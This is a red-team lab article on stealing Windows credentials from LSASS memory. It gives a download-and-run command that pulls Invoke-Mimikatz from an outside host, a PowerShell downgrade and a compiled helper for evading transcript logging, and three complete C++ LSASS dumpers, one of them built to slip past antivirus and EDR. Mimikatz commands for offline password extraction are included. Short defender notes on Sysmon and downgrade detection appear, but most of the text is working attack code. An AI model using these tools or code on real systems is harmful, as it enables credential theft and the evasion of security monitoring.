# LSASS Credential Dumping & Custom MiniDumpWriteDump Labs

**[← Back to Articles Catalog](../README.md)** · **[🦊 Fox Main Cheat Sheet](../../README.md)**

> [!NOTE]
> **Category:** `Red Team / Credential Access` · **Reading Time:** `~12 min`  
> **Topics:** `lsass`, `mimikatz`, `procdump`, `comsvcs`, `minidumpwritedump`, `c++`, `edr-evasion`  
>
> Hands-on credential dumping labs with step-by-step commands, screenshots, and custom C++ MiniDumpWriteDump code for offline Mimikatz extraction.

---

## Overview

- [Part 1: Dumping LSASS Process Memory](#part-1-dumping-lsass-process-memory)
- [Execution](#execution)
- [Observations](#observations)
  - [Transcript Logging #1](#transcript-logging-1)
  - [Cannot Start Transcript](#cannot-start-transcript)
  - [Empty Transcript - Weird](#empty-transcript---weird)
  - [Dumping Credentials Locally](#dumping-credentials-locally)
  - [Dumping Credentials From a Different Process Ancestry](#dumping-credentials-from-a-different-process-ancestry)
  - [Transcript Logging #2](#transcript-logging-2)
  - [Back to PowerShell 2.0](#back-to-powershell-20)
  - [Bypassing w/o Downgrading](#bypassing-wo-downgrading)
- [References](#references)
- [Part 2: Custom C++ MiniDumpWriteDump & Signature Evasion](#part-2-custom-c-minidumpwritedump--signature-evasion)
- [MiniDumpWriteDump to Disk](#minidumpwritedump-to-disk)
  - [Code](#code)
  - [Demo](#demo)
  - [Why it's worth it?](#why-its-worth-it)
  - [Observations](#observations-1)
- [MiniDumpWriteDump to Memory using MiniDump Callbacks](#minidumpwritedump-to-memory-using-minidump-callbacks)
  - [Code](#code-1)
  - [Demo](#demo-1)
  - [Other Ways](#other-ways)
- [MiniDumpWriteDump + PssCaptureSnapshot](#minidumpwritedump--psscapturesnapshot)
- [References](#references-1)

---

## Part 1: Dumping LSASS Process Memory

## Execution

**File: `attacker@victim`**
```csharp
powershell IEX (New-Object System.Net.Webclient).DownloadString('http://10.0.0.5/Invoke-Mimikatz.ps1') ; Invoke-Mimikatz -DumpCreds
```


Hashes and plain text passwords of the compromised system are dumped to the console:

![](../.assets/labs/pwdump-mimikatz-results.webp)

## Observations

The process commandline is blatantly showing what is happening in this case, however, you should assume that file names and script argument names will be changed/obfuscated by a sophisticated attacker:

![victim host inspection](../.assets/labs/pwdump-mimikatz.png)

As a defender, if your logs show a script being downloaded and executed in memory in a "relatively" short timespan, this should raise your suspicion and the host should be investigated further to make sure it is not compromised:

![](../.assets/labs/pwdump-mimikatz-sysmon.png)

### Transcript Logging #1

PowerShell transcript logging should allow you to see the commands entered into the console and their outputs, however I got some unexpected results at first.

For the first test, I setup transcript logging in my powershell (version 2.0) profile:

```bash
Start-Transcript -Path C:\transcript.txt
```


> [!WARNING]
> Note that enabling transcription logging is not recommended from powershell profiles, since `powershell -nop` will easily bypass this defence - best if logging is enabled via GPOs.

### Cannot Start Transcript

First thing I noticed was that if at least one powershell instance was already running on the victim system, the transcript could not be started (assume because the file is in use already), which makes sense, but is not helpful for the victim at all:

![](../.assets/labs/pwdump-transcript-cant-start.png)

This could be fixed by amending the PS profile so that the the transcript gets saved to a file the OS chooses itself rather than hardcoding it or in other words, doing `Start-Transcript` without specifying the path will do just fine.

### Empty Transcript - Weird

Below shows three windows stacked - top to bottom:

1. Attacker's console via a netcat reverse shell using cmd.exe, issuing a command to dump credentials with mimikatz powershell script. Note how it says that the transcript was started and the mimikatz output follows;
2. **Empty (!)** transcript logging file transcript.txt on the victim system;
3. Process explorer on the victim system showing the process ancestry of the reverse shell cmd.exe PID `616` which had spawned the powershell process (mentioned in point 1) that ran the mimikatz script;

![](../.assets/labs/pwdump-transcript-empty.png)

As can be seen from the above screenshot, the transcript.txt is empty although mimikatz ran successfully and dumped the credentials. \
\
This brings up a question if I am doing something wrong or if this is a limitation of some sort in transcript logging, so I will be trying to:

* dump credentials from a different process ancestry
* dump credentials locally on the victim system (as if I was doing it via RDP)
* upgrade powershell to 5.0+

### Dumping Credentials Locally

This works as expected and the transcript.txt gets populated with mimikatz output:

![](../.assets/labs/pwdump-mimikatz-transcript_1_.webp)

### Dumping Credentials From a Different Process Ancestry

Tried dumping creds from the ancestry: \
`powershell > nc > cmd > powershell` instead of `cmd > nc > cmd > powershell` - to no avail.

### Transcript Logging #2

I have updated my Powershell version from 2.0 to 5.1 and repeated credential dumping remotely `(cmd > nc > cmd > powershell)` process ancestry, same like the first time, where the transcript.txt came back empty. This time, however, the results are different - the output is logged this time:

![Powershell 5.1 transcribing powershell console remotely with no issues](../.assets/labs/pwdump-transcript-working.png)

### Back to PowerShell 2.0

Even though the victim system now has Powershell 5.0 that is capable of transcript logging, we can abuse the `-version 2` switch of the powershell.exe binary like so:

```bash
powershell -version 2 IEX (New-Object System.Net.Webclient).DownloadString('http://10.0.0.5/Invoke-Mimikatz.ps1') ; Invoke-Mimikatz -DumpCreds
```

... and the transcript will again become useless:

![](../.assets/labs/pwdump-ps2-no-transcript.png)

This abuse, however, allows defenders to look for logs showing commandline arguments that suggest powershell is being downgraded and flag them as suspicious activity:

![](../.assets/labs/pwdump-powershell-downgrade.png)

### Bypassing w/o Downgrading

Another technique allowing to bypass the transcript logging without downgrading is possible by using a compiled c# program by [Ben Turner](https://gist.githubusercontent.com/benpturner/d62eb027a518b3743520a34d3aecb915/raw/32d96dafe148c784706b0dc7ed1d0fbbab51c354/posh.cs):



Compile the code .cs code:

```csharp
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /out:C:\experimemts\transcript-bypass\bypass.exe C:\experiments\transcript-bypass.cs /reference:System.Management.Automation.dll
```


We can then launch the transcript-bypass and use powershell and not worry about the transcript, because although the file will be created, it will be showing this:

![](../.assets/labs/pwdump-bypass-no-downgrade.png)

I wanted to check if I could find any traces of non-powershell.exe processes creating transcript files in the logs, so I updated the sysmon config:

**File: `sysmonconfig.xml`**
```markup
<FileCreate onmatch="include">
    <TargetFilename condition="end with">.txt</TargetFilename>
</FileCreate>
```


...and while I could see powershell.exe creating transcript files:

![](../.assets/labs/powershell-transcript-logs.png)

I could not get sysmon to log the transcript.txt file creation event caused by the `bypass.exe` although the file got successfully created!

## References

<https://attack.mitre.org/wiki/Technique/T1003>

<https://www.fireeye.com/blog/threat-research/2016/02/greater_visibilityt.html>

---

## Part 2: Custom C++ MiniDumpWriteDump & Signature Evasion

This lab explores multiple ways of how we can write a simple `lsass` process dumper using `MiniDumpWriteDump` API. Lsass process dumps created with `MiniDumpWriteDump` can be loaded to mimikatz offline, where credential materials could be extracted.

> [!WARNING]
> Note that you may get flagged by AVs/EDRs for reading lsass process memory. Depending on what AV/EDR you are dealing with, see other notes:\
> Bypassing Cylance and other AVs/EDRs by Unhooking Windows APIs and Full DLL Unhooking with C++

## MiniDumpWriteDump to Disk

It's possible to use `MiniDumpWriteDump` API call to dump lsass process memory.

### Code

**File: `dumper.cpp`**
```cpp
#include "stdafx.h"
#include <windows.h>
#include <DbgHelp.h>
#include <iostream>
#include <TlHelp32.h>
using namespace std;

int main() {
	DWORD lsassPID = 0;
	HANDLE lsassHandle = NULL; 

	// Open a handle to lsass.dmp - this is where the minidump file will be saved to
	HANDLE outFile = CreateFile(L"lsass.dmp", GENERIC_ALL, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);

	// Find lsass PID	
	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	PROCESSENTRY32 processEntry = {};
	processEntry.dwSize = sizeof(PROCESSENTRY32);
	LPCWSTR processName = L"";

	if (Process32First(snapshot, &processEntry)) {
		while (_wcsicmp(processName, L"lsass.exe") != 0) {
			Process32Next(snapshot, &processEntry);
			processName = processEntry.szExeFile;
			lsassPID = processEntry.th32ProcessID;
		}
		wcout << "[+] Got lsass.exe PID: " << lsassPID << endl;
	}
	
	// Open handle to lsass.exe process
	lsassHandle = OpenProcess(PROCESS_ALL_ACCESS, 0, lsassPID);
	
	// Create minidump
	BOOL isDumped = MiniDumpWriteDump(lsassHandle, lsassPID, outFile, MiniDumpWithFullMemory, NULL, NULL, NULL);
	
	if (isDumped) {
		cout << "[+] lsass dumped successfully!" << endl;
	}
	
    return 0;
}
```




Do not forget to add `dbghelp.lib` as a dependency in the Linker > Input settings for your C++ project if the compiler is giving you a hard time:

![](../.assets/labs/Screenshot_from_2019-03-23_17-01-44.png)

> [!NOTE]
> Or simply include at the top of the source code:\
> `#pragma comment (lib, "Dbghelp.lib")`

### Demo

1. Execute CreateMiniDump.exe (compiled file above) or compile your own binary
2. Lsass.dmp gets dumped to the working directory
3. Take the lsass.dmp offline to your attacking machine
4. Open mimikatz and load in the dump file
5. Dump passwords

**File: `attacker`**
```csharp
.\createminidump.exe
.\mimikatz.exe
sekurlsa::minidump c:\temp\lsass.dmp
sekurlsa::logonpasswords
```


![](../.assets/labs/Peek_2019-03-23_22-16.gif)

### Why it's worth it?

See how Windows Defender on Windows 10 is flagging up mimikatz immediately... but allows running CreateMiniDump.exe? Good for us - we get lsass.exe dumped to `lsass.dmp`:

![](../.assets/labs/Peek_2019-03-23_21-25.gif)

..which then can be read in mimikatz offline:

![](../.assets/labs/Screenshot_from_2019-03-23_21-26-41.png)

Of ourse, there is Sysinternal's `procdump` that does the same thing and it does not get flagged by Windows defender, but it is always good to know there are alternatives you could turn to if you need to for whatever reason.

### Observations

As mentioned earlier, the code above uses a native windows API call `MiniDumpWriteDump` to make a memory dump of a given process. If you are on the blue team and trying to write detections for these activities, you may consider looking for processes loading in `dbghelp.dll` module and calling `MiniDumpWriteDump` function:

![](../.assets/labs/Screenshot_from_2019-03-23_17-08-29.png)

## MiniDumpWriteDump to Memory using MiniDump Callbacks

By default, `MiniDumpWriteDump` will dump lsass process memory to disk, however it's possible to use `MINIDUMP_CALLBACK_INFORMATION` callbacks to create a process minidump and store it memory, where we could encrypt it before dropping to disk or exfiltrate it over the network.

### Code

The below code shows how we can create a minidump for lsass and store its buffer in memory, where we can process it as required:

```cpp
#include <windows.h>
#include <DbgHelp.h>
#include <iostream>
#include <TlHelp32.h>
#include <processsnapshot.h>
#pragma comment (lib, "Dbghelp.lib")

using namespace std;

// Buffer for saving the minidump
LPVOID dumpBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, 1024 * 1024 * 75);
DWORD bytesRead = 0;

BOOL CALLBACK minidumpCallback(
	__in     PVOID callbackParam,
	__in     const PMINIDUMP_CALLBACK_INPUT callbackInput,
	__inout  PMINIDUMP_CALLBACK_OUTPUT callbackOutput
)
{
	LPVOID destination = 0, source = 0;
	DWORD bufferSize = 0;

	switch (callbackInput->CallbackType)
	{
		case IoStartCallback:
			callbackOutput->Status = S_FALSE;
			break;

		// Gets called for each lsass process memory read operation
		case IoWriteAllCallback:
			callbackOutput->Status = S_OK;
			
			// A chunk of minidump data that's been jus read from lsass. 
			// This is the data that would eventually end up in the .dmp file on the disk, but we now have access to it in memory, so we can do whatever we want with it.
			// We will simply save it to dumpBuffer.
			source = callbackInput->Io.Buffer;
			
			// Calculate location of where we want to store this part of the dump.
			// Destination is start of our dumpBuffer + the offset of the minidump data
			destination = (LPVOID)((DWORD_PTR)dumpBuffer + (DWORD_PTR)callbackInput->Io.Offset);
			
			// Size of the chunk of minidump that's just been read.
			bufferSize = callbackInput->Io.BufferBytes;
			bytesRead += bufferSize;
			
			RtlCopyMemory(destination, source, bufferSize);
			
			printf("[+] Minidump offset: 0x%x; length: 0x%x\n", callbackInput->Io.Offset, bufferSize);
			break;

		case IoFinishCallback:
			callbackOutput->Status = S_OK;
			break;

		default:
			return true;
	}
	return TRUE;
}

int main() {
	DWORD lsassPID = 0;
	DWORD bytesWritten = 0;
	HANDLE lsassHandle = NULL;
	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	LPCWSTR processName = L"";
	PROCESSENTRY32 processEntry = {};
	processEntry.dwSize = sizeof(PROCESSENTRY32);

	// Get lsass PID
	if (Process32First(snapshot, &processEntry)) {
		while (_wcsicmp(processName, L"lsass.exe") != 0) {
			Process32Next(snapshot, &processEntry);
			processName = processEntry.szExeFile;
			lsassPID = processEntry.th32ProcessID;
		}
		printf("[+] lsass PID=0x%x\n",lsassPID);
	}

	lsassHandle = OpenProcess(PROCESS_ALL_ACCESS, 0, lsassPID);
	
	// Set up minidump callback
	MINIDUMP_CALLBACK_INFORMATION callbackInfo;
	ZeroMemory(&callbackInfo, sizeof(MINIDUMP_CALLBACK_INFORMATION));
	callbackInfo.CallbackRoutine = &minidumpCallback;
	callbackInfo.CallbackParam = NULL;

	// Dump lsass
	BOOL isDumped = MiniDumpWriteDump(lsassHandle, lsassPID, NULL, MiniDumpWithFullMemory, NULL, NULL, &callbackInfo);

	if (isDumped) 
	{
		// At this point, we have the lsass dump in memory at location dumpBuffer - we can do whatever we want with that buffer, i.e encrypt & exfiltrate
		printf("\n[+] lsass dumped to memory 0x%p\n", dumpBuffer);
		HANDLE outFile = CreateFile(L"c:\\temp\\lsass.dmp", GENERIC_ALL, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	
		// For testing purposes, let's write lsass dump to disk from our own dumpBuffer and check if mimikatz can work it
		if (WriteFile(outFile, dumpBuffer, bytesRead, &bytesWritten, NULL))
		{
			printf("\n[+] lsass dumped from 0x%p to c:\\temp\\lsass.dmp\n", dumpBuffer, bytesWritten);
		}
	}
	
	return 0;
}
```

Thanks [Niall Newman](https://twitter.com/NiallNSec) for pointing me to [SafetyDump](https://github.com/m0rv4i/SafetyDump/blob/master/SafetyDump/Program.cs) by [@m0rv4i](https://twitter.com/m0rv4i), who implemented `MiniDumpWriteDump` with callbacks in C#, which I used as a guide for implementing the callback logic.

### Demo

On the left, `0x00000135B8291040` (`dumpBuffer`) gets populated with minidump data after the `MiniDumpWriteDump` API is called.

On the right, we're executing the same code and it says that the minidump was written to our buffer at `0x000001AEA0BC4040`. For testing purposes, bytes from the same buffer `0x000001AEA0BC4040` were also written to `c:\temp\lsass.dmp` using `WriteFile`, so that we could load the lsass dump to mimikatz (bottom right) and ensure it's not corrupted and credentials can be retrieved:

![MiniDumpWriteDump dumping lsass process to a memory location](../.assets/labs/minidumpwritedump-dump-to-memory.gif)

> [!NOTE]
> If you ever try using `MiniDumpWriteDump` to dump process memory to memory using named pipes, you will notice that the minidump file "kind of" gets created, but mimikatz is not able to read it. That's because the minidump buffer is actually written non-sequentially (you can see this from the screenshot in the top right corner - note the differing offsets of the write operations of the minidump data), so when you are reading the minidump using named pipes, you simply are writting the minidump data in incorrect order, which effectively produces a corrupted minidump file.

### Other Ways

Below are links to a couple of other cool solutions to the same problem.

Custom `MiniDumpWriteDump` implementation, based on the one from ReactOS:

<https://github.com/rookuu/BOFs/tree/main/MiniDumpWriteDump>

Hooking `dbgcore.dll!Win32FileOutputProvider::WriteAll` to intercept the minidump data before it's written to disk:

<https://adepts.of0x.cc/hookson-hootoff/>

## MiniDumpWriteDump + PssCaptureSnapshot

`PssCaptureSnapshot` is another Windows API that lets us dump lsass process using `MiniDumpWriteDump` that may help us sneak past some AVs/EDRs for now.

> [!NOTE]
> The benefit of using `PssCaptureSnapshot` is that when `MiniDumpWriteDump` is called from your malware, it will not be reading lsass process memory directly and instead will do so from the process's snapshot.

Below is the modified dumper code that uses the `PssCaptureSnapshot` to obtain a snapshot of the lsass process. The handle that is returned by the `PssCaptureSnapshot` is then used in the `MiniDumpWriteDump` call instead of the lsass process handle. This is done via the minidump callback:

```cpp
#include "stdafx.h"
#include <windows.h>
#include <DbgHelp.h>
#include <iostream>
#include <TlHelp32.h>
#include <processsnapshot.h>
#pragma comment (lib, "Dbghelp.lib")

using namespace std;

BOOL CALLBACK MyMiniDumpWriteDumpCallback(
	__in     PVOID CallbackParam,
	__in     const PMINIDUMP_CALLBACK_INPUT CallbackInput,
	__inout  PMINIDUMP_CALLBACK_OUTPUT CallbackOutput
)
{
	switch (CallbackInput->CallbackType)
	{
	case 16: // IsProcessSnapshotCallback
		CallbackOutput->Status = S_FALSE;
		break;
	}
	return TRUE;
}

int main() {
	DWORD lsassPID = 0;
	HANDLE lsassHandle = NULL;
	HANDLE outFile = CreateFile(L"c:\\temp\\lsass.dmp", GENERIC_ALL, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	PROCESSENTRY32 processEntry = {};
	processEntry.dwSize = sizeof(PROCESSENTRY32);
	LPCWSTR processName = L"";

	if (Process32First(snapshot, &processEntry)) {
		while (_wcsicmp(processName, L"lsass.exe") != 0) {
			Process32Next(snapshot, &processEntry);
			processName = processEntry.szExeFile;
			lsassPID = processEntry.th32ProcessID;
		}
		wcout << "[+] Got lsass.exe PID: " << lsassPID << endl;
	}

	lsassHandle = OpenProcess(PROCESS_ALL_ACCESS, 0, lsassPID);

	HANDLE snapshotHandle = NULL;
	DWORD flags = (DWORD)PSS_CAPTURE_VA_CLONE | PSS_CAPTURE_HANDLES | PSS_CAPTURE_HANDLE_NAME_INFORMATION | PSS_CAPTURE_HANDLE_BASIC_INFORMATION | PSS_CAPTURE_HANDLE_TYPE_SPECIFIC_INFORMATION | PSS_CAPTURE_HANDLE_TRACE | PSS_CAPTURE_THREADS | PSS_CAPTURE_THREAD_CONTEXT | PSS_CAPTURE_THREAD_CONTEXT_EXTENDED | PSS_CREATE_BREAKAWAY | PSS_CREATE_BREAKAWAY_OPTIONAL | PSS_CREATE_USE_VM_ALLOCATIONS | PSS_CREATE_RELEASE_SECTION;
	MINIDUMP_CALLBACK_INFORMATION CallbackInfo;
	ZeroMemory(&CallbackInfo, sizeof(MINIDUMP_CALLBACK_INFORMATION));
	CallbackInfo.CallbackRoutine = &MyMiniDumpWriteDumpCallback;
	CallbackInfo.CallbackParam = NULL;

	PssCaptureSnapshot(lsassHandle, (PSS_CAPTURE_FLAGS)flags, CONTEXT_ALL, (HPSS*)&snapshotHandle);

	BOOL isDumped = MiniDumpWriteDump(snapshotHandle, lsassPID, outFile, MiniDumpWithFullMemory, NULL, NULL, &CallbackInfo);

	if (isDumped) {
		cout << "[+] lsass dumped successfully!" << endl;
	}

	PssFreeSnapshot(GetCurrentProcess(), (HPSS)snapshotHandle);
	return 0;
}
```

![](../.assets/labs/capture-snapshot-lsass.gif)

Note that this is the way `procdump.exe` works when `-r` flag is specified:

![procdump help](../.assets/labs/image_358_.png)

To confirm, if we execute procdump like so:

```
procdump -accepteula -r -ma lsass.exe lsass.dmp
```

...and inspect the APIs that are being called under the hood, we will see that `procdump` is indeed dynamically resolving the `PssCaptureSnapshot` address inside the `kernel32.dll`:

![](../.assets/labs/image_359_.png)

## References

<https://docs.microsoft.com/en-us/windows/desktop/api/minidumpapiset/nf-minidumpapiset-minidumpwritedump>

<https://docs.microsoft.com/en-us/windows/desktop/api/tlhelp32/nf-tlhelp32-createtoolhelp32snapshot>

<https://docs.microsoft.com/en-us/previous-versions/windows/desktop/proc_snap/export-a-process-snapshot-to-a-file>

<https://docs.microsoft.com/en-us/windows/win32/api/processsnapshot/nf-processsnapshot-psscapturesnapshot>

<https://github.com/m0rv4i/SafetyDump/blob/master/SafetyDump/Program.cs>

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
